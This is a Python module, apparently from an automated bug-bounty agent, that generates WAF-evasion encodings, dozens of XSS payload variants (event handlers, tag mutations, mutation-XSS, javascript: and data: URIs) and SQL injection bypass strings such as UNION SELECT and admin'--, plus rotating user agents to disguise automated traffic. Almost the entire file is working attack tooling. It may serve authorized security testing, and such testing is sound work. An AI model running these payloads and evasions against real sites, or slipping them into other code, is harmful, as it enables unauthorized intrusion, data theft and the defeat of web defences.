"""
Bug Bounty Agent - WAF Bypass Engine
Encoding tricks and evasion techniques to get payloads through WAFs.
"""

import urllib.parse
import html
import base64
import logging

logger = logging.getLogger(__name__)


def encode_payload(payload: str, technique: str) -> str:
    """Apply a specific encoding technique to a payload."""
    encoders = {
        "url_encode": lambda p: urllib.parse.quote(p, safe=''),
        "double_url": lambda p: urllib.parse.quote(urllib.parse.quote(p, safe=''), safe=''),
        "html_entities": lambda p: ''.join(f'&#{ord(c)};' for c in p),
        "hex_entities": lambda p: ''.join(f'&#x{ord(c):x};' for c in p),
        "unicode_escape": lambda p: ''.join(f'\\u{ord(c):04x}' for c in p),
        "case_mix": lambda p: ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(p)),
        "null_bytes": lambda p: '%00'.join(list(p)),
        "tab_newline": lambda p: '%09'.join(list(p)),
        "concat_js": _js_concat,
        "string_fromcharcode": _fromcharcode,
        "base64_js": lambda p: f'eval(atob("{base64.b64encode(p.encode()).decode()}"))',
        "svg_encode": lambda p: f'<svg/onload={p}>',
        "img_encode": lambda p: f'<img src=x onerror={p}>',
        "body_encode": lambda p: f'<body/onload={p}>',
        "details_encode": lambda p: f'<details/open/ontoggle={p}>',
        "marquee_encode": lambda p: f'<marquee/onstart={p}>',
    }

    encoder = encoders.get(technique)
    if encoder:
        return encoder(payload)
    return payload


def _js_concat(payload: str) -> str:
    """Convert string to JS concatenation."""
    parts = [f"'{c}'" for c in payload]
    return '+'.join(parts)


def _fromcharcode(payload: str) -> str:
    """Convert to String.fromCharCode."""
    codes = ','.join(str(ord(c)) for c in payload)
    return f'String.fromCharCode({codes})'


def generate_xss_bypasses(base_payload: str = "alert(1)") -> list[dict]:
    """Generate WAF bypass variants for XSS payloads."""
    bypasses = []

    # Category 1: Tag variations
    tag_variants = [
        f'<script>{base_payload}</script>',
        f'<ScRiPt>{base_payload}</ScRiPt>',
        f'<scr<script>ipt>{base_payload}</scr</script>ipt>',
        f'<script/>{base_payload}</script>',
        f'<script >{base_payload}</script>',
        f'<script\t>{base_payload}</script>',
        f'<script\n>{base_payload}</script>',
        f'<script/x>{base_payload}</script>',
    ]
    for v in tag_variants:
        bypasses.append({"payload": v, "technique": "tag_variation", "category": "xss"})

    # Category 2: Event handlers (no script tag needed)
    events = [
        f'<img src=x onerror={base_payload}>',
        f'<img/src=x onerror={base_payload}>',
        f'<svg onload={base_payload}>',
        f'<svg/onload={base_payload}>',
        f'<body onload={base_payload}>',
        f'<input onfocus={base_payload} autofocus>',
        f'<input/onfocus={base_payload}/autofocus>',
        f'<details open ontoggle={base_payload}>',
        f'<marquee onstart={base_payload}>',
        f'<video src=x onerror={base_payload}>',
        f'<audio src=x onerror={base_payload}>',
        f'<iframe src="javascript:{base_payload}">',
        f'<object data="javascript:{base_payload}">',
        f'<a href="javascript:{base_payload}">click</a>',
        f'<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror={base_payload} src=1>">',
    ]
    for v in events:
        bypasses.append({"payload": v, "technique": "event_handler", "category": "xss"})

    # Category 3: Encoding bypasses
    encoding_techniques = [
        ("url_encode", f'<script>{base_payload}</script>'),
        ("double_url", f'<script>{base_payload}</script>'),
        ("html_entities", f'<script>{base_payload}</script>'),
        ("hex_entities", f'<script>{base_payload}</script>'),
        ("case_mix", f'<script>{base_payload}</script>'),
    ]
    for tech, p in encoding_techniques:
        bypasses.append({
            "payload": encode_payload(p, tech),
            "technique": f"encoding_{tech}",
            "category": "xss",
        })

    # Category 4: JavaScript alternatives (no alert keyword)
    js_alts = [
        f'<script>prompt(1)</script>',
        f'<script>confirm(1)</script>',
        f'<script>print()</script>',
        f'<script>window["al"+"ert"](1)</script>',
        f'<script>self["al"+"ert"](1)</script>',
        f'<script>top[/al/.source+/ert/.source](1)</script>',
        f'<script>[].constructor.constructor("return alert(1)")()</script>',
        f'<script>eval(atob("YWxlcnQoMSk="))</script>',
        f'<script>{_fromcharcode(base_payload)}</script>',
        f'<script>setTimeout("{base_payload}",0)</script>',
        f'<script>setInterval("{base_payload}",0)</script>',
    ]
    for v in js_alts:
        bypasses.append({"payload": v, "technique": "js_alternative", "category": "xss"})

    # Category 5: Protocol tricks
    protocol_tricks = [
        f'javascript:{base_payload}',
        f'javaSCRIPT:{base_payload}',
        f'java%0ascript:{base_payload}',
        f'java%09script:{base_payload}',
        f'java%0dscript:{base_payload}',
        f'\\x6Aavascript:{base_payload}',
        f'data:text/html,<script>{base_payload}</script>',
        f'data:text/html;base64,{base64.b64encode(f"<script>{base_payload}</script>".encode()).decode()}',
    ]
    for v in protocol_tricks:
        bypasses.append({"payload": v, "technique": "protocol_trick", "category": "xss"})

    return bypasses


def generate_sqli_bypasses(original: str = "' OR '1'='1") -> list[dict]:
    """Generate WAF bypass variants for SQLi payloads."""
    bypasses = []

    variants = [
        # Comment tricks
        "' OR '1'='1' --",
        "' OR '1'='1' #",
        "' OR '1'='1'/*",
        "' /*!OR*/ '1'='1'",

        # Case mixing
        "' oR '1'='1",
        "' Or '1'='1",

        # Whitespace alternatives
        "'+OR+'1'='1",
        "'%09OR%09'1'='1",
        "'%0aOR%0a'1'='1",
        "'/**/OR/**/'1'='1",

        # Double encoding
        "%27%20OR%20%271%27=%271",
        "%2527%2520OR%2520%25271%2527=%25271",

        # No quotes
        "1 OR 1=1",
        "1) OR (1=1",
        "1')) OR (('1'='1",

        # UNION variants
        "' UNION SELECT NULL--",
        "' /*!UNION*/ /*!SELECT*/ NULL--",
        "' UNION%09SELECT%09NULL--",
        "' uNiOn SeLeCt NULL--",

        # String concatenation
        "' OR 'a'='a",
        "' OR 1=1 OR ''='",
        "admin'--",
        "admin'#",

        # Hex encoding
        "' OR 0x31=0x31--",
        "' OR CHAR(49)=CHAR(49)--",
    ]

    for v in variants:
        bypasses.append({"payload": v, "technique": "sqli_bypass", "category": "sqli"})

    return bypasses


def get_random_user_agents() -> list[str]:
    """Get a rotation of realistic user agents."""
    return [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPad; CPU OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 OPR/110.0.0.0",
    ]


def get_bypass_count() -> dict:
    """Get total bypass payload counts."""
    xss = generate_xss_bypasses()
    sqli = generate_sqli_bypasses()
    return {
        "xss_bypasses": len(xss),
        "sqli_bypasses": len(sqli),
        "user_agents": len(get_random_user_agents()),
        "encoding_techniques": 15,
        "total": len(xss) + len(sqli),
    }
